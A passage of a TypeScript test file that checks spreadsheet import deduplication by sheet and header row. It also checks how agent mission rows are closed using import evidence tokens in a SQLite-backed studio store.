    const b = await fx.imp({ path: "two.xlsx", dataset: "item_list", sheet: "Jasa", row: "S2-1" })
    expect([b.unchanged, b.importId, b.rows, b.obsoleted]).toEqual([false, "I-000002", 3, 2])
    expect(fx.q(`SELECT nama FROM src_src013_item_list WHERE status = 'active' ORDER BY source_row`)).toEqual([{ nama: "Instalasi" }, { nama: "Pelatihan" }, { nama: "Garansi" }])
    // the same sheet again is unchanged and names the import that holds its rows
    const c = await fx.imp({ path: "two.xlsx", dataset: "item_list", sheet: "Jasa", row: "S2-2" })
    expect([c.unchanged, c.importId, c.rows]).toEqual([true, "I-000003", 3])
    expect(c.dataLog).toContain("reuses I-000002, unchanged, 3 rows")
    // back to the first sheet (named this time; the default resolves to it): a real import again
    const d = await fx.imp({ path: "two.xlsx", dataset: "item_list", sheet: "Barang", row: "S2-3" })
    expect([d.unchanged, d.importId, d.rows, d.obsoleted]).toEqual([false, "I-000004", 2, 3])
    expect(fx.q(`SELECT id, rows, sheet FROM meta_import ORDER BY id`)).toEqual([
      { id: "I-000001", rows: 2, sheet: "Barang" },
      { id: "I-000002", rows: 3, sheet: "Jasa" },
      { id: "I-000003", rows: 0, sheet: "Jasa" },
      { id: "I-000004", rows: 2, sheet: "Barang" },
    ])
    // the default sheet resolves to Barang: unchanged against I-000004
    const e = await fx.imp({ path: "two.xlsx", dataset: "item_list", row: "S2-4" })
    expect([e.unchanged, e.dataLog.includes("reuses I-000004")]).toEqual([true, true])
    fx.host.closeAll()
  })

  // G-FIX1 (C116, FIX1-I1): the header row is part of the key too.
  test("same bytes and sheet, another headerRow: a real import; meta_import records header_row", async () => {
    const fx = await fixture()
    fx.write("RAB.xlsx", rabBook())
    const a = await fx.imp({ path: "RAB.xlsx", dataset: "rab", headerRow: 4 })
    expect([a.unchanged, a.importId, a.rows]).toEqual([false, "I-000001", 3])
    const b = await fx.imp({ path: "RAB.xlsx", dataset: "rab", headerRow: 3, row: "S2-1" })
    expect([b.unchanged, b.importId]).toEqual([false, "I-000002"])
    const c = await fx.imp({ path: "RAB.xlsx", dataset: "rab", headerRow: 3, row: "S2-2" })
    expect([c.unchanged, c.importId]).toEqual([true, "I-000003"])
    expect(c.dataLog).toContain("reuses I-000002, unchanged")
    expect(fx.q(`SELECT id, sheet, header_row, table_index FROM meta_import ORDER BY id`)).toEqual([
      { id: "I-000001", sheet: "RAB", header_row: 4, table_index: null },
      { id: "I-000002", sheet: "RAB", header_row: 3, table_index: null },
      { id: "I-000003", sheet: "RAB", header_row: 3, table_index: null },
    ])
    fx.host.closeAll()
  })

  describe("a collection row closes with the reused token", () => {
    const RUN = join(BASE, "wired")
    const PROJECT = join(RUN, "project")
    mkdirSync(PROJECT, { recursive: true })
    const store = new SqliteStudioStore()
    const ready = store.open(join(RUN, "store"), { release: "1.3.7", log: () => {}, agentClock: () => Date.now() })
    afterAll(async () => {
      await store.close()
    })
    const ROOT: MissionWriteOptions = { autonomousMode: true }
    const tx = <T>(fn: (t: StoreTx) => T): Promise<T> => store.transaction(async (t) => fn(t))
    async function outcome(p: Promise<unknown>): Promise<{ code: string; details: Record<string, unknown> }> {
      try {
        await p
        return { code: "ok", details: {} }
      } catch (e) {
        if (e instanceof StoreError) return { code: e.code, details: (e.details ?? {}) as Record<string, unknown> }
        throw e
      }
    }

    test("later rows re-import the file row 1 imported: their own reused token closes them; the old token is foreign", async () => {
      await ready
      const MS = store.missions
      const m = "2026-11-24_g3b-wired"
      const row = (id: string, output: string) => ({
        id,
        phase: "implementation",
        kind: "implementation",
        title: "Collect vendor list",
        agent: "data-collector",
        model: { tier: "thinker" },
        deps: [],
        size: "S",
        status: "pending",
        output,
        verification: "import recorded",
        resources: ["project-database:collect"],
      })
      const rows = [
        row("1", "data:import:I-000001"),
        // cites the import of row 1 (the pre-C104 reply token of an unchanged re-import)
        row("2", "data:import:I-000001"),
        // prose output: the G-14c collection gate (DATA_COLLECTION_NOT_STORED) alone decides
        row("3", "vendor list re-imported into the project database"),
        // the reused token of this row's own re-import
        row("4", "data:import:I-000004"),
      ]
      await tx((t) => MS.create(t, { id: m, title: "Wired", type: "feature-release", owner: "master-controller", project: { dir: PROJECT }, rows } as never, ROOT))
      await tx((t) => MS.recordDecision(t, m, { id: "C1", by: "controller", date: "2026-11-24", text: "self-approved", autonomous: true } as never, ROOT))
      await tx((t) => MS.approve(t, m, "C1", ROOT))
      const patch = (patches: RowPatch[]) => tx((t) => MS.updateRows(t, m, patches, {}, ROOT))

      const fx = await fixture(m, RUN, PROJECT)
      fx.write("sources/vendor.xlsx", vendorBook())
      const imp = (row: string) => importData({ mission: m, row, source: "SRC-013", dataset: "vendor_list", path: "sources/vendor.xlsx" }, { host: fx.host, paths: fx.deps })

      await patch([{ id: "1", status: "running" }])
      const first = await imp("1")
      expect(first.evidence).toBe("data:import:I-000001")
      expect((await patch([{ id: "1", status: "done", note: "imported" }])).results[0]).toMatchObject({ ok: true })

      // row 2 cites the earlier import: it belongs to row 1, so row 2 has no evidence of its own
      await patch([{ id: "2", status: "running" }])
      const second = await imp("2")
      expect([second.unchanged, second.evidence]).toEqual([true, "data:import:I-000002"])
      expect(await outcome(patch([{ id: "2", status: "done", note: "same file" }]))).toMatchObject({ code: "OUTPUT_MISSING", details: { row: "2", evidence: "data:import:I-000001", cause: "data-foreign" } })

      // row 3: the G-14c collection gate (U16) with G-14c's reader. Called directly: the Studio store's reader is
      // G-14b's until G-14c's wiring lands, and that one has no rowInputs (the rule is then off in the store path).
      await patch([{ id: "3", status: "running" }])
      const collection = () =>
        tx((t) => {
          const startAt = rowDispatchedAt(t, m, "3") ?? 0
          return rowDataCollection(t, { id: m, projectDir: PROJECT }, { id: "3", kind: "implementation", resources: ["project-database:collect"] }, startAt, [], new ProjectDataCollection())
        })
      const before = await collection()
      expect(before.ok ? "ok" : before.error.code).toBe("DATA_COLLECTION_NOT_STORED")
      expect((await imp("3")).evidence).toBe("data:import:I-000003")
      expect((await collection()).ok).toBe(true)
      expect((await patch([{ id: "3", status: "done", note: "same file, reused" }])).results[0]).toMatchObject({ ok: true })

      // row 4: the reused token named in its output closes it
      await patch([{ id: "4", status: "running" }])
      const fourth = await imp("4")
      expect([fourth.unchanged, fourth.evidence, fourth.rows]).toEqual([true, "data:import:I-000004", 3])
      expect((await patch([{ id: "4", status: "done", note: "same file, reused" }])).results[0]).toMatchObject({ ok: true })

      expect(MS.get(m)!.mission.rows.map((x: { id: string; status: string }) => `${x.id}:${x.status}`)).toEqual(["1:done", "2:running", "3:done", "4:done"])
      fx.host.closeAll()
    })
  })
})
